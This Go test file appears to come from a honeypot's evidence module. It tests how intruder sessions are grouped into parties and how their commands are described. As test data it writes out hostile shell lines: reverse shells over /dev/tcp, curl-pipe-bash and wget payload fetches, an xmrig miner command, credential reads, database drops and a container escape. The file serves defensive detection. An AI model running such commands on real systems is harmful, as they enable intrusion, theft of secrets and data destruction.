package evidence

import (
	"encoding/json"
	"fmt"
	"net/netip"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/source"
	"github.com/the-it-dept/honeypot/internal/taken"
)

var began = time.Date(2026, 1, 2, 3, 0, 0, 0, time.UTC)

// tale writes events of one visitor, a second apart.
func tale(j *Journal, from, session string, at time.Time, l ...event.Event) {
	for i, e := range l {
		e.SrcIP, e.Session, e.Time = netip.MustParseAddr(from), session, at.Add(time.Duration(i)*time.Second)
		if e.Service == "" {
			e.Service = "ssh"
		}
		j.Write(e)
	}
}

func login(user, pass string, ok bool) event.Event {
	return event.Event{Kind: event.Login, User: user, Password: pass, Data: map[string]any{"accepted": ok}}
}

func runs(s string) event.Event { return event.Event{Kind: event.Command, Command: s} }

func kex(hassh string) event.Event {
	return event.Event{Kind: "ssh.kex", Data: map[string]any{"hassh": hassh}}
}

func whats(p Party) (l []string) {
	for _, s := range p.Steps {
		l = append(l, s.What)
	}
	return l
}

func TestOneKitIsOneParty(t *testing.T) {
	j := NewJournal()
	for i := range 7 {
		at := began.Add(time.Duration(i) * time.Hour)
		tale(j, fmt.Sprintf("192.0.%d.%d", i%3, i+1), fmt.Sprint("a", i), at, kex("aaaa"), login("root", "x", false), login("root", fmt.Sprint("pw", i), true),
			runs("uname -a; nproc"), runs(fmt.Sprintf("cd /tmp && wget http://198.51.100.%d/x%d.sh", i+1, i)), runs("chmod +x /tmp/x.sh"), runs("crontab /tmp/c"))
		tale(j, fmt.Sprintf("203.0.113.%d", i+1), fmt.Sprint("b", i), at, kex("bbbb"), login("admin", "x", false), login("root", "y", false))
	}
	st := j.Tell(began, 10)
	if len(st.Parties) != 2 {
		t.Fatalf("%d parties: %+v", len(st.Parties), st.Parties)
	}
	a, b := st.Parties[0], st.Parties[1]
	if a.Did != "entered" || a.Visits != 7 || a.Addresses != 7 || a.Nets != 3 || a.Client != "HASSH aaaa" || !strings.HasPrefix(a.Entry, "over SSH as root with the password pw") || !strings.HasSuffix(a.Entry, ", at try 2") {
		t.Errorf("%+v", a)
	}
	if want := []string{"looked at what machine it is", "fetched files", "made files executable", "put jobs in cron"}; !slices.Equal(whats(a), want) {
		t.Errorf("%q", whats(a))
	}
	if b.Did != "tried" || b.Visits != 7 || b.Tries != 14 || !slices.Equal(b.Users, []string{"admin", "root"}) {
		t.Errorf("%+v", b)
	}
	if st = j.Tell(began.Add(330*time.Minute), 10); st.Parties[0].Visits != 1 {
		t.Errorf("the last half hour has %d visits", st.Parties[0].Visits)
	}
}

func TestWhatTheyLeftAndWhereItCalls(t *testing.T) {
	const wallet = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa" // the first there was
	j := NewJournal()
	tale(j, "192.0.2.1", "a", began, login("root", "x", true),
		event.Event{Kind: "persistence.key", User: "root", File: "/root/.ssh/authorized_keys", Key: "SHA256:k", Data: map[string]any{"comment": "mdrfckr"}},
		event.Event{Kind: "persistence.account", User: "svc", Data: map[string]any{"action": "useradd"}},
		event.Event{Kind: "persistence.service", File: "/etc/systemd/system/x.service", Data: map[string]any{"action": "enable", "unit": "x"}},
		event.Event{Kind: "persistence.cron", User: "root", Data: map[string]any{"added": "* * * * * /tmp/.x\n"}},
		event.Event{Kind: event.FileUpload, File: "/tmp/.x", SHA256: strings.Repeat("ab", 32), Size: 1000},
		event.Event{Kind: "cloud.call", Data: map[string]any{"cloud": "aws", "action": "sts:GetCallerIdentity", "whose": "bait"}},
		event.Event{Kind: "cloud.call", Data: map[string]any{"cloud": "aws", "action": "sts", "whose": "unknown"}},
		event.Event{Kind: "persistence.cloud", Data: map[string]any{"cloud": "aws", "what": "a key"}},
		event.Event{Kind: "cloud.instances", Data: map[string]any{"type": "p5.48xlarge"}},
		runs("./xmrig -o pool.example.net:3333 -u "+wallet))
	tale(j, "192.0.2.2", "m", began, event.Event{Kind: event.RansomNote, Service: "mysql", Data: map[string]any{"where": "RECOVER_YOUR_DATA", "text": "send mail to who@mail.example and money to " + wallet}})
	st := j.Tell(began, 10)
	if len(st.Parties) != 1 { // by the wallet
		t.Fatalf("%+v", st.Parties)
	}
	p := st.Parties[0]
	if want := []Family{{"Outlaw, also called Dota", "the key comment mdrfckr"}, {"Database ransom", "the table RECOVER_YOUR_DATA"}}; !slices.Equal(p.Families, want) {
		t.Errorf("%+v", p.Families)
	}
	for _, want := range []string{"used the keys of the machine at a cloud", "tried keys from elsewhere at a cloud", "made themselves a way back into a cloud account", "asked for machines in the cloud"} {
		if !slices.Contains(whats(p), want) {
			t.Errorf("not told: %s", want)
		}
	}
	var left []string
	for _, l := range p.Left {
		left = append(left, l.Kind+" "+l.What)
	}
	if want := []string{"SSH key SHA256:k mdrfckr", "account svc", "service x", "cron * * * * * /tmp/.x", "file /tmp/.x", "demand RECOVER_YOUR_DATA"}; !slices.Equal(left, want) {
		t.Errorf("%q", left)
	}
	if want := []Mark{{Wallet, wallet}, {Pool, "pool.example.net:3333"}, {Mail, "who@mail.example"}}; !slices.Equal(p.Calls, want) {
		t.Errorf("%+v", p.Calls)
	}
}

// A pool that a miner of theirs signed in at says who is paid; the pool's own name, which half the world uses, ties nobody
// to anybody.
func TestMinersThatSignedIn(t *testing.T) {
	signs := func(pool, wallet string) event.Event {
		return event.Event{Kind: event.Mining, Data: map[string]any{"pool": pool, "wallet": wallet, "worker": "r1", "coin": "xmr", "accepted": true}}
	}
	one, two := "4"+strings.Repeat("A", 94), "4"+strings.Repeat("B", 94)
	j := NewJournal()
	tale(j, "192.0.2.1", "a", began, login("root", "x", true), signs("pool.supportxmr.com:3333", one))
	tale(j, "198.51.100.2", "b", began, login("admin", "y", true), signs("pool.supportxmr.com:3333", two))
	tale(j, "203.0.113.3", "c", began, login("test", "z", true), signs("pool.supportxmr.com:443", one))
	st := j.Tell(began, 10)
	if len(st.Parties) != 2 {
		t.Fatalf("%d parties: %+v", len(st.Parties), st.Parties)
	}
	p := st.Parties[0]
	if p.Visits != 2 || !slices.Contains(whats(p), "set a miner up") || !slices.Contains(p.Calls, Mark{Wallet, one}) || !slices.Contains(p.Calls, Mark{Pool, "pool.supportxmr.com:3333"}) {
		t.Errorf("%+v", p)
	}
	j = NewJournal() // and one who takes this machine for a pool has set nothing up in it
	tale(j, "192.0.2.9", "d", began, event.Event{Kind: event.Mining, Service: "catchall", Data: map[string]any{"wallet": one}})
	if p := j.Tell(began, 10).Parties; len(p) > 0 && (slices.Contains(whats(p[0]), "set a miner up") || p[0].Did == "acted") {
		t.Errorf("%+v", p[0])
	}
}

func TestBaitTiesTwoTogether(t *testing.T) {
	taken := event.Event{Kind: event.BaitTaken, Service: "http", Data: map[string]any{"baits": []any{"database password"}, "where": "GET /.env"}}
	used := func(sure bool) event.Event {
		return event.Event{Kind: event.BaitUsed, User: "root", Data: map[string]any{"bait": "database password", "in": "a login", "taken_by": "192.0.2.1", "taken_session": "a", "taken_where": "GET /.env", "after_s": 240.0, "sure": sure}}
	}
	for _, sure := range []bool{true, false} {
		j := NewJournal()
		tale(j, "192.0.2.1", "a", began, taken)
		tale(j, "198.51.100.1", "b", began.Add(4*time.Minute), login("root", "Pewter-1", true), used(sure), runs("id"))
		st := j.Tell(began, 10)
		if want := map[bool]int{true: 1, false: 2}[sure]; len(st.Parties) != want {
			t.Fatalf("sure %v: %d parties", sure, len(st.Parties))
		}
		p := st.Parties[0]
		if p.Entry != "over SSH as root with the database password that was left as bait" || len(p.Baits) != 1 || p.Baits[0].After != 240 || p.Baits[0].TakenBy != "192.0.2.1" {
			t.Errorf("%+v", p)
		}
	}
}

func TestWhoIsNew(t *testing.T) {
	j := NewJournal()
	key := event.Event{Kind: "persistence.key", User: "SECRET", Key: "SHA256:SECRET", Data: map[string]any{"comment": "mdrfckr"}}
	tale(j, "192.0.2.1", "web", began.Add(-time.Second), event.Event{Kind: "http.attack", Service: "http", Tags: []string{"secrets"}})
	tale(j, "192.0.2.1", "a", began, login("root", "SECRET", true), key)
	tale(j, "198.51.100.1", "b", began.Add(time.Minute), login("root", "SECRET", true), key)
	if what, ok := j.First(netip.MustParseAddr("192.0.2.1")); !ok || what != "Outlaw, also called Dota, 192.0.2.1 over ssh. Left behind: SSH key." {
		t.Errorf("%q", what)
	}
	for _, a := range []string{"198.51.100.1", "203.0.113.1"} {
		if what, ok := j.First(netip.MustParseAddr(a)); ok {
			t.Errorf("%s: %q", a, what)
		}
	}
}

// TestGuessesDoNotHideTheBreakIn has somebody guess over a connection each, get in, and give each command in one.
func TestGuessesDoNotHideTheBreakIn(t *testing.T) {
	j := NewJournal()
	for i := range 40 {
		tale(j, "192.0.2.1", fmt.Sprint("guess", i), began.Add(time.Duration(i)*time.Second), login("root", fmt.Sprint(i), i > 35))
	}
	for i := range 20 {
		tale(j, "192.0.2.1", fmt.Sprint("in", i), began.Add(time.Duration(50+i)*time.Second), runs("uname -a"))
	}
	tale(j, "192.0.2.1", "last", began.Add(80*time.Second), event.Event{Kind: "persistence.key", User: "root", Key: "SHA256:k"})
	if what, ok := j.First(netip.MustParseAddr("192.0.2.1")); !ok {
		t.Errorf("it is not told of: %q", what)
	}
	if p := j.Tell(began, 1).Parties[0]; p.Sessions[0] != "last" || p.Sessions[1] != "in0" || len(p.Sessions) != maxVisited {
		t.Errorf("%q", p.Sessions)
	}
}

// TestBaitIsToldOfForEachService has one come with the same credential again and again.
func TestBaitIsToldOfForEachService(t *testing.T) {
	j := NewJournal()
	for i := range 20 {
		for _, service := range []string{"mysql", "ssh"} {
			tale(j, "192.0.2.1", service, began.Add(time.Duration(i)*time.Second), event.Event{Kind: event.BaitUsed, Service: service, Data: map[string]any{"bait": "database password", "in": "a login"}})
		}
	}
	tale(j, "192.0.2.1", "a", began.Add(time.Minute), event.Event{Kind: event.BaitTaken, Service: "http", Data: map[string]any{"baits": []any{"one", "two"}}}, event.Event{Kind: "http.attack", Service: "http", Tags: []string{"scanner", "secrets"}})
	p := j.Tell(began, 1).Parties[0]
	if len(p.Baits) != 2 || p.Baits[0].Service != "mysql" || p.Baits[1].Service != "ssh" {
		t.Errorf("%+v", p.Baits)
	}
	if !slices.Equal(p.Steps[1].Items, []string{"one", "two"}) || !slices.Equal(p.Steps[2].Items, []string{"secrets"}) {
		t.Errorf("%+v", p.Steps)
	}
}

// TestAStoryThatIsWatched asks for the story after each event, as a dashboard that is open does, and once at the end.
func TestAStoryThatIsWatched(t *testing.T) {
	who := []string{"192.0.2.1", "192.0.2.2", "192.0.2.3"}
	does := [][]event.Event{
		{kex("aaaa"), login("root", "x", true), runs("uname -a"), runs("nvidia-smi"), runs("ollama list"), runs("wget http://203.0.113.7/a.sh -O /tmp/a")},
		{kex("aaaa"), login("root", "x", true), runs("uname -a"), runs("masscan 192.0.2.0/24"), runs("rm -rf /tmp"), runs("history -c")},
		{kex("aaaa"), login("root", "x", false), login("root", "y", false), login("root", "z", false), login("root", "a", false), login("root", "b", false)},
	}
	watched, once := NewJournal(), NewJournal()
	for i := range does[0] {
		for v, l := range does {
			at := began.Add(time.Duration(10*i+v) * time.Second)
			tale(watched, who[v], who[v], at, l[i])
			tale(once, who[v], who[v], at, l[i])
			watched.Tell(began, 10)
		}
	}
	a, b := watched.Tell(began, 10), once.Tell(began, 10)
	if len(a.Parties) != 3 || len(b.Parties) != 3 {
		t.Fatalf("%d and %d parties: %+v", len(a.Parties), len(b.Parties), a.Parties)
	}
	for i := range a.Parties {
		if x, y := a.Parties[i], b.Parties[i]; x.Visits != 1 || x.Address != y.Address || x.Did != y.Did || !slices.Equal(whats(x), whats(y)) {
			t.Errorf("%+v\nis not %+v", x, y)
		}
	}
	if len(watched.parties) != 3 {
		t.Errorf("%d parties are held", len(watched.parties))
	}
}

// TestOneWithManyAddressesPushesNobodyOut has a break-in, and then somebody with a /48 who does more, each time otherwise.
func TestOneWithManyAddressesPushesNobodyOut(t *testing.T) {
	j := NewJournal()
	key := func(i int) event.Event {
		return event.Event{Kind: "persistence.key", User: "root", Key: fmt.Sprint("SHA256:", i)}
	}
	tale(j, "192.0.2.1", "a", began, login("root", "x", true), key(-1))
	for i := range 2 * maxParties {
		tale(j, fmt.Sprintf("2001:db8:0:%x::1", i), fmt.Sprint(i), began.Add(time.Duration(i)*time.Second), login("root", "x", true), key(i), runs("uname -a"))
	}
	st := j.Tell(began, maxParties)
	if !slices.ContainsFunc(st.Parties, func(p Party) bool { return p.Address.String() == "192.0.2.1" }) {
		t.Errorf("the first is not among %d", len(st.Parties))
	}
}

// TestAPartyOwnsNoMoreThanItMay joins ever more parties to one.
func TestAPartyOwnsNoMoreThanItMay(t *testing.T) {
	j := NewJournal()
	key := func(k string) event.Event { return event.Event{Kind: "persistence.key", User: "root", Key: k} }
	n := 0
	visit := func(l ...event.Event) {
		n++
		tale(j, fmt.Sprintf("2001:db8:0:%x::1", n), fmt.Sprint(n), began.Add(time.Duration(n)*time.Second), l...)
		j.leave(j.open[source.Of(netip.MustParseAddr(fmt.Sprintf("2001:db8:0:%x::1", n)))])
	}
	visit(key("all"))
	for i := range 50 {
		var l []event.Event
		for k := range maxKeys {
			l = append(l, key(fmt.Sprint(i, " ", k)))
		}
		visit(l...)
		visit(key("all"), l[0])
	}
	for p := range j.parties {
		if len(p.keys) > maxOwned {
			t.Errorf("%d keys", len(p.keys))
		}
	}
	for k, p := range j.owner {
		if !j.parties[p.root()] {
			t.Errorf("%q belongs to nobody", k)
		}
	}
}

// TestNobodyMakesOneOfTwo has a visitor with the keys of two parties that are each known from three networks.
func TestNobodyMakesOneOfTwo(t *testing.T) {
	j := NewJournal()
	key := func(k string) event.Event { return event.Event{Kind: "persistence.key", User: "root", Key: k} }
	for i := range 3 {
		tale(j, fmt.Sprintf("192.0.2.%d", i+1), fmt.Sprint("a", i), began, key("SHA256:one"))
		tale(j, fmt.Sprintf("198.51.100.%d", i+1), fmt.Sprint("b", i), began, key("SHA256:two"))
	}
	j.Tell(began, 1)
	tale(j, "203.0.113.1", "c", began, key("SHA256:one"), key("SHA256:two"))
	if st := j.Tell(began, 10); len(st.Parties) != 2 {
		t.Fatalf("%d parties", len(st.Parties))
	}
}

// TestTheSameClientIsNotTheSameParty has strangers who look around with the ssh that comes with every system.
func TestTheSameClientIsNotTheSameParty(t *testing.T) {
	j := NewJournal()
	for i, l := range [][]string{{"id", "uname -a", "nvidia-smi", "ps aux"}, {"whoami", "cat /proc/cpuinfo", "nvidia-smi -L", "top -bn1"}, {"id", "uname -a", "nvidia-smi", "ps aux"}} {
		in := login("root", "x", true)
		in.Client, in.Data["hassh"] = "SSH-2.0-OpenSSH_9.9 Ubuntu-3", "aaaa"
		events := []event.Event{kex("aaaa"), in}
		for _, c := range l {
			events = append(events, runs(c))
		}
		tale(j, fmt.Sprintf("192.0.%d.1", i), fmt.Sprint("a", i), began, events...)
	}
	st := j.Tell(began, 10)
	if len(st.Parties) != 2 {
		t.Fatalf("%d parties", len(st.Parties))
	}
	for _, p := range st.Parties {
		if p.Client != "HASSH aaaa OpenSSH_9.9" {
			t.Errorf("client %q", p.Client)
		}
	}
}

// TestWhatAnybodyFetches has two who each try whether the machine has a network, and two with a file of their own.
func TestWhatAnybodyFetches(t *testing.T) {
	get := func(url, sum string) event.Event {
		return event.Event{Kind: event.Download, URL: url, SHA256: strings.Repeat(sum, 64), Size: 577}
	}
	for _, c := range []struct {
		one, two string
		parties  int
	}{
		{"http://example.com/", "http://example.com", 2},
		{"https://sts.us-east-1.amazonaws.com", "https://sts.us-east-1.amazonaws.com", 2},
		{"https://s3.amazonaws.com/", "https://s3.amazonaws.com/", 2},
		{"https://s3.amazonaws.com/drop/x.sh", "https://s3.amazonaws.com/drop/x.sh", 1},
		{"https://drop.s3.amazonaws.com/", "https://drop.s3.amazonaws.com/", 1},
		{"http://198.51.100.1/x", "http://198.51.100.2/y", 1},
	} {
		j := NewJournal()
		tale(j, "192.0.2.1", "a", began, runs("id"), get(c.one, "a"))
		tale(j, "203.0.113.1", "b", began, runs("ls -la /etc /opt"), runs("ps"), get(c.two, "a"))
		if st := j.Tell(began, 10); len(st.Parties) != c.parties {
			t.Errorf("%s and %s: %d parties", c.one, c.two, len(st.Parties))
		}
	}
}

func TestAJournalTakesInAnother(t *testing.T) {
	now, before := NewJournal(), NewJournal()
	tale(before, "192.0.2.1", "a", began, login("root", "x", true), event.Event{Kind: "persistence.key", User: "root", Key: "SHA256:one"})
	tale(before, "192.0.2.9", "x", began, login("root", "x", true), event.Event{Kind: "persistence.key", User: "root", Key: "SHA256:other"})
	tale(now, "198.51.100.1", "b", began.Add(time.Hour), login("root", "x", true), event.Event{Kind: "persistence.key", User: "root", Key: "SHA256:one"})
	now.Tell(began, 10)
	now.Take(before)
	st := now.Tell(began, 10)
	if len(st.Parties) != 2 || st.Parties[0].Visits != 2 || st.Parties[0].Addresses != 2 {
		t.Fatalf("%+v", st.Parties)
	}
	now.Forget(began.Add(time.Minute))
	if st = now.Tell(began, 10); len(st.Parties) != 1 {
		t.Fatalf("%d parties are left", len(st.Parties))
	}
}

// TestAJournalIsBounded has visitors who make up everything they can.
func TestAJournalIsBounded(t *testing.T) {
	j := NewJournal()
	long := strings.Repeat("x", 1000)
	for i := range 12_000 {
		from := netip.AddrFrom4([4]byte{10, byte(i >> 16), byte(i >> 8), byte(i)}).String()
		in := login(long, fmt.Sprint(i, long), true)
		in.Client = fmt.Sprint(i)
		tale(j, from, fmt.Sprint(i), began.Add(time.Duration(i)*time.Millisecond), in, event.Event{Kind: event.Command, Command: fmt.Sprintf("wget http://%d.example.net/%s; chmod +x %s", i, long, strings.Map(func(r rune) rune { return r - '0' + 'g' }, fmt.Sprint(i))+long)},
			event.Event{Kind: event.FileUpload, File: "/tmp/" + fmt.Sprint(i) + long, SHA256: fmt.Sprintf("%064x", i), Size: 100}, event.Event{Kind: event.BaitUsed, Data: map[string]any{"bait": long, "taken_session": fmt.Sprint(i, long), "sure": true}})
	}
	if len(j.open) > maxSittings || len(j.parties) > maxParties || j.held > maxTold || j.weight > maxTold {
		t.Fatalf("%d sittings, %d parties, %d and %d bytes", len(j.open), len(j.parties), j.held, j.weight)
	}
	for k, p := range j.owner {
		if !j.parties[p.root()] {
			t.Fatalf("%q belongs to a party that is gone", k)
		}
	}
	if st := j.Tell(began, 10); len(st.Parties) != 10 || st.Dropped == 0 {
		t.Fatalf("%d parties, %d dropped", len(st.Parties), st.Dropped)
	}
	tale(j, "192.0.2.1", "end", began.Add(24*time.Hour), runs("id"))
	if len(j.open) != 1 {
		t.Fatalf("%d sittings are open a day later", len(j.open))
	}
}

func TestWhatACommandIsFor(t *testing.T) {
	for _, x := range []struct{ command, want string }{
		{"uname -a", "looked at what machine it is"},
		{"id; whoami", "looked at who they are and who else is there"},
		{"cat /proc/cpuinfo | grep name && nvidia-smi", "looked at what machine it is, looked at the GPUs"},
		{"cat ~/.aws/credentials", "looked for credentials"},
		{"cd /tmp; curl -fsSL http://192.0.2.1:8080/a.sh | bash", "fetched files 192.0.2.1:8080"},
		{"pkill -9 xmrig; rm -rf /tmp/.x", "stopped programs, most likely those of rivals, removed files"},
		{"ps aux | grep -E 'xmrig|minerd' | head", "looked at what is running"},
		{"cat /opt/xmrig/config.json; systemctl status xmrig", ""},
		{"pkill xmrig; cd /tmp && ./xmrig -o pool.example.com:3333", "stopped programs, most likely those of rivals, set a miner up"},
		{"echo $(pgrep xmrig) || nohup /tmp/.x/xmrig -c /tmp/.x/c.json &", "looked at what is running, started a program in the background, set a miner up"},
		{"echo 'root:x'|chpasswd", "changed passwords"},
		{"bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", "opened a shell to a server of theirs"},
		{"0<&196;exec 196<>/dev/tcp/192.0.2.1/4444; sh <&196 >&196 2>&196", "opened a shell to a server of theirs"},
		{"exec 5<>/dev/tcp/192.0.2.1/4444;cat <&5 | while read line; do $line 2>&5 >&5; done", "opened a shell to a server of theirs"},
		{"sh 5<> /dev/tcp/192.0.2.1/4444 0<&5", "opened a shell to a server of theirs 192.0.2.1"},
		{"exec 3<>/dev/tcp/192.0.2.1/80; printf 'GET /a.sh HTTP/1.0\\r\\n\\r\\n' >&3; cat <&3 > /tmp/a.sh; sh /tmp/a.sh", ""}, // a download, which has an event of its own
		{"timeout 3 bash -c 'echo > /dev/tcp/192.0.2.1/22' && echo open", ""},
		{"(crontab -l; echo '* * * * * /tmp/x') | crontab -", "put jobs in cron"},
		{"crontab -r", "emptied cron"},
		{"unset HISTFILE; history -c", "removed their traces"},
		{"tar xf dota.tar.gz && chmod 777 dota", "unpacked what they had brought, made files executable"},
		{"SHOW DATABASES", "looked at which databases there are"},
		{"SELECT * FROM `invoices`", "read tables invoices"},
		{"DROP DATABASE IF EXISTS `shop`", "deleted databases shop"},
		{"COPY x FROM PROGRAM 'id'", "had the database run programs"},
		{"slaveof 192.0.2.1 6379", "told Redis to follow a server of theirs"},
		{"docker run -v /:/mnt alpine chroot /mnt sh", "tried to get out of a container"},
		{"ls", ""},
		{"echo the valid identity", ""},
		{"SET AUTOCOMMIT=0", ""},
	} {
		var got []string
		var r reader
		for range 2 { // the second time from memory
			got = nil
			for _, f := range r.read(x.command) {
				got = append(got, strings.TrimSpace(f.what+" "+f.item))
			}
		}
		if s := strings.Join(got, ", "); s != x.want {
			t.Errorf("%q: %q, not %q", x.command, s, x.want)
		}
	}
}

func TestAStoryIsJSON(t *testing.T) {
	j := NewJournal()
	tale(j, "192.0.2.1", "a", began, login("root", "x", true), runs("id"))
	b, err := json.Marshal(j.Tell(began, 1))
	if err != nil || !strings.Contains(string(b), `"did":"entered"`) {
		t.Fatalf("%v: %s", err, b)
	}
}

// A thief takes a checkpoint in many pieces, and a key.
func TestTaken(t *testing.T) {
	j := NewJournal()
	took := func(p, state string, sent, size int64, conns int, more map[string]any) event.Event {
		d := map[string]any{"state": state, "sent": sent, "how": "dd", "connections": conns, "from": []string{"192.0.2.7"}, "what": taken.Kind(p), "precious": taken.Precious(p)}
		for k, v := range more {
			d[k] = v
		}
		return event.Event{Kind: event.FileTaken, File: p, Size: size, Data: d}
	}
	const pt = "/raid/ckpt/run-1234/step-8000/rank0.pt"
	tale(j, "192.0.2.7", "a", began, login("root", "x", true), runs("ls /raid"), took(pt, "begun", 1<<20, 41<<30, 1, nil), took(pt, "going on", 32<<30/10, 41<<30, 16, nil))
	tale(j, "192.0.2.7", "b", began.Add(time.Minute), took("/root/.ssh/id_ed25519", "whole", 411, 411, 1, map[string]any{"how": "cat"}))
	p := j.Tell(began, 5).Parties[0]
	if len(p.Taken) != 2 || p.Did != "entered" {
		t.Fatalf("%+v", p)
	}
	for i, want := range []string{"all 411 bytes of the secret /root/.ssh/id_ed25519, by cat", "3.2 GB of 41 GB of the checkpoint run-1234/step-8000 (rank0.pt), by dd in 16 connections, going on"} {
		if got := p.Taken[i].String(); got != want {
			t.Errorf("%q, want %q", got, want)
		}
	}
}

// Two whose commands say to the same place that they ran are one party as well.
func TestWhereTheyCheckIn(t *testing.T) {
	in := event.Event{Kind: event.CheckIn, Host: "probe7.abc123.oast.fun", Data: map[string]any{"place": "oast abc123", "how": "dns"}}
	j := NewJournal()
	tale(j, "192.0.2.1", "a", began, login("root", "x", true), in)
	tale(j, "192.0.2.2", "b", began, login("root", "x", true), in)
	st := j.Tell(began, 10)
	if len(st.Parties) != 1 || len(st.Parties[0].Calls) == 0 || st.Parties[0].Calls[0] != (Mark{Drop, "oast abc123"}) {
		t.Fatalf("%+v", st.Parties)
	}
}

// Two who have things sent to the same bot are one party. That they stole the same file does not make two one.
func TestWhereTheirLootGoes(t *testing.T) {
	sent := func(place, host string, more ...any) event.Event {
		e := event.Event{Kind: event.LootSent, Host: host, URL: "https://" + host + "/x", SHA256: strings.Repeat("cd", 32), Size: 1000, Data: map[string]any{"baits": []string{"AWS key"}}}
		if place != "" {
			e.Data["place"] = place
		}
		for i := 0; i+1 < len(more); i += 2 {
			e.Data[more[i].(string)] = more[i+1]
		}
		return e
	}
	j := NewJournal()
	tale(j, "192.0.2.1", "a", began, login("root", "x", true), sent("telegram bot 7012345678", "api.telegram.org"))
	tale(j, "192.0.2.2", "b", began, login("root", "x", true), sent("telegram bot 7012345678", "api.telegram.org"),
		event.Event{Kind: "cloud.call", Data: map[string]any{"cloud": "sendgrid", "action": "POST /v3/mail/send", "whose": "bait", "outcome": "taken; it only seemed to go", "to": []string{"a@example.com"}}})
	tale(j, "192.0.2.3", "c", began, login("root", "x", true), sent("", "drop.example.net"))
	tale(j, "192.0.2.4", "d", began, login("root", "x", true), sent("", "transfer.sh"))
	st := j.Tell(began, 10)
	if len(st.Parties) != 3 {
		t.Fatalf("%d parties", len(st.Parties))
	}
	i := slices.IndexFunc(st.Parties, func(p Party) bool { return len(p.Calls) > 0 && p.Calls[0] == Mark{Drop, "telegram bot 7012345678"} })
	if i < 0 || st.Parties[i].level != Acted {
		t.Fatalf("%+v", st.Parties)
	}
	for _, want := range []string{"had what they found sent to", "had messages sent with the keys of the machine, which only seemed to go"} {
		if !slices.Contains(whats(st.Parties[i]), want) {
			t.Errorf("not told: %s, only %q", want, whats(st.Parties[i]))
		}
	}
	if !slices.ContainsFunc(st.Parties, func(p Party) bool { return slices.Contains(p.Calls, Mark{Host, "drop.example.net"}) }) {
		t.Errorf("a server of theirs is missing: %+v", st.Parties)
	}
}

// A bot has a number, which anybody may know. A mailbox or a topic may have somebody's name.
func TestOnlyNumberedPlacesArePublic(t *testing.T) {
	var l []Indicator
	for _, s := range []string{"telegram bot 7012345678", "discord webhook 1234567890123456789", "mail to somebody@example.com", "ntfy topic somebody", "slack hook T0/B0"} {
		l = append(l, Indicator{Kind: Drop, Value: s, First: began, Last: began, Networks: settled})
	}
	var got []string
	for _, i := range Public(l, nil, NewWords(nil, nil, nil), nil) {
		got = append(got, i.Value)
	}
	if want := []string{"discord webhook 1234567890123456789", "telegram bot 7012345678"}; !slices.Equal(got, want) {
		t.Errorf("%q", got)
	}
}

// A miner tells where the money goes even when that is only in its configuration.
func TestAMinerThatRan(t *testing.T) {
	j := NewJournal()
	wallet := "zz1qwertyuiopasdfghjklzxcvbnm" // of no coin that has a known shape
	tale(j, "192.0.2.1", "a", began, login("root", "Pewter-1", true), event.Event{Kind: "miner.start", Service: "ssh", File: "/tmp/.x/kworker", SHA256: strings.Repeat("ab", 32), Host: "pool.example.net", Command: "./kworker",
		Data: map[string]any{"program": "XMRig", "pool": "pool.example.net:3333", "wallet": wallet, "worker": "r1", "more_pools": []any{"two.example.net:443 " + wallet}}})
	p := j.Tell(began, 10).Parties[0]
	if want := []Mark{{Wallet, wallet}, {Pool, "pool.example.net:3333"}, {Pool, "two.example.net:443"}}; !slices.Equal(p.Calls, want) {
		t.Errorf("%+v", p.Calls)
	}
	if !slices.Contains(whats(p), "set a miner up") || !strings.Contains(fmt.Sprint(p), "XMRig for pool.example.net:3333") {
		t.Errorf("%v\n%+v", whats(p), p)
	}
}
